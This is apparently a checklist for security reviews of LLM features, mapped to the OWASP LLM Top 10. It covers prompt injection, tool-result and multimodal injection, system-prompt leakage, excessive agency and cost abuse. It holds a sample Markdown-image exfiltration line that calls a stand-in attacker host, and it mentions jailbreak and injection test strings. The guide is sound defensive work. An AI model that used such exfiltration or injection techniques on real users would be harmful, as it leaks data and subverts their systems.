# LLM and AI feature security

Maps to: OWASP Top 10 for LLM Applications (2025), NIST AI RMF, MITRE ATLAS. Applies to chat assistants, translation,
summarisation, speech, vision, agents with tools, RAG, and any code that sends data to or acts on a model's output.

**Model output is untrusted input. Model input may contain other people's data and attacker instructions. The model
is not a security boundary.**

## OWASP LLM Top 10 checklist

| # | Risk | What to check |
|---|---|---|
| LLM01 | **Prompt injection** (direct and indirect) | Where does untrusted text enter prompts: user messages, documents, web pages, OCR/transcripts, filenames, email, retrieved chunks, other users' content, tool results? Can that text change the instructions, leak the system prompt, call tools, or alter the output shown to others? System/user separation used (roles, delimiters); instructions never concatenated with data as a single string without structure; output format enforced (schema/JSON mode) and validated; tool calls need authorisation outside the model |
| LLM02 | **Sensitive information disclosure** | Does the prompt contain secrets, other users' data, internal URLs, API keys, system prompts with business secrets? Is conversation memory/RAG scoped per user/tenant? Can the model be asked for another user's data? Are logs of prompts and outputs stored, who can read them, how long? What does the provider retain/train on (contract/settings)? |
| LLM03 | **Supply chain** | model and SDK provenance and versions, third-party plugins/tools/MCP servers, datasets, model files (pickle), prompt templates from the internet |
| LLM04 | **Data and model poisoning** | training/fine-tune/RAG sources user-writable? feedback loops? embeddings store write access? |
| LLM05 | **Improper output handling** | model output rendered as HTML/Markdown (XSS, image-URL exfiltration `![](https://attacker/?q=SECRET)`), inserted into SQL, shell, file paths, URLs (SSRF), code `eval`, or used as authorisation input. Encode/validate per sink as in 14 |
| LLM06 | **Excessive agency** | tools/functions/agents with more power than needed (file, shell, email, payments, DB write); no human confirmation for destructive/outward actions; tool arguments not validated; tool permissions = user's permissions, not the service's |
| LLM07 | **System prompt leakage** | assume the system prompt is public; no secrets or access-control logic in it |
| LLM08 | **Vector and embedding weaknesses** | RAG store isolation per tenant, access control at retrieval time, poisoned documents, embedding inversion of sensitive data |
| LLM09 | **Misinformation / overreliance** | for translation, medical, legal, financial or safety outputs: disclaimers, confidence, human review, no automatic high-stakes decisions on model output |
| LLM10 | **Unbounded consumption** | cost abuse and denial of wallet: per-user and global quotas (tokens, requests, audio minutes, image/document size, concurrency), max input length, max output tokens, timeouts, streaming limits, loop/agent step caps, anonymous access limited, budget alerts and a kill switch; recursion/retry storms; expensive models gated by plan |

## Additional checks

- **Provider credentials:** keys server-side only (never in the app/browser); least-privilege cloud service account (Vertex/Bedrock/Azure OpenAI: only the model-invoke role); separate keys per environment; quotas and budget alerts configured in the cloud console (owner action); key rotation; **keys ever shared in chat/tickets are compromised**.
- **Endpoint auth:** AI endpoints require authenticated users, enforce plan limits **server-side**, count usage atomically (race-free), and cannot be called with a forged plan or unlimited guest accounts (see 26).
- **Input limits:** maximum characters, audio duration, image dimensions and file size checked before calling the provider; reject or truncate; reject unsupported types; streaming/WebSocket sessions have max duration and idle timeout.
- **Content safety:** provider safety settings; filters for illegal content where relevant; abuse reporting path; no generation of other people's private data.
- **PII to provider:** minimise (do not send identifiers when not needed); DPA/zero-retention options; region; inform users (16).
- **Multimodal:** images/documents/audio containing hidden instructions (text in images, metadata, white-on-white text, PDF annotations); OCR output treated as untrusted text.
- **Agents/tools:** allowlist tools per task, validate parameters with schemas, run with minimal credentials, sandbox code execution (no network, no secrets, resource limits), log every tool call, require human approval for irreversible actions, prevent tool-result prompt injection from escalating (e.g. reading a web page then sending email).
- **Output exfiltration channels:** Markdown images/links auto-fetched by clients, link previews, tool calls to attacker URLs; strip or proxy external images; allowlist link domains.
- **Conversation/history:** saved chats encrypted and access-controlled; context window does not mix users; shared rooms do not leak private prompts.
- **Prompt and model versioning:** prompts in version control, reviewed like code; changes tested against an injection suite.
- **Error handling:** provider errors/rate limits do not leak keys, internal URLs or raw payloads to clients; fallbacks do not silently switch to a less safe provider/key.
- **Test suite:** a small set of injection and abuse tests runs in CI (known payloads, jailbreak strings, long inputs, output-injection strings), with a fake model for deterministic tests; promptfoo/garak for deeper checks on a test deployment only.

## Generated content committed to the repository

Machine translations, generated copy, code, data or documentation that is checked in is model output shipped to every
user, and nobody reads all of it. Validate it **automatically**: in the script that writes it (reject and regenerate)
and in CI over **all** entries, old ones too.

- placeholders and format specifiers identical to the source (names and counts);
- no markup, script or link that the source does not have;
- no leaked model tokens or chatter: special tokens, role markers, reasoning text, code fences, "Here is the…";
- the correct writing system for the target language (Unicode script), allowing listed names and units;
- not empty or truncated; valid encoding and file format.

These checks do not judge meaning: list human (or native-speaker) review under "Not verified" until someone has done it.

## How to review

1. Find every model call (`generateContent`, `chat.completions`, `messages.create`, `invoke`, SDK clients) and note: who can trigger it, what goes in, what comes out, where output goes next, cost per call, limits.
2. Build a table of **untrusted sources → prompt**, and **model output → sinks**.
3. Check the limits and quota code paths for races and bypasses; try (locally, with a fake provider) to call with oversized inputs and many concurrent requests.

## Fix and regression tests

Server-side quotas and caps; schema-validated outputs; encode on output; remove secrets from prompts; scope retrieval by
tenant; confirm-before-act for tools. Tests: oversized input rejected; quota exhausted → 429 without a provider call
(assert the fake provider was not called); output containing `<script>`/Markdown image is rendered inert; tool call
with out-of-policy arguments rejected; injection string in a document does not change the output format.
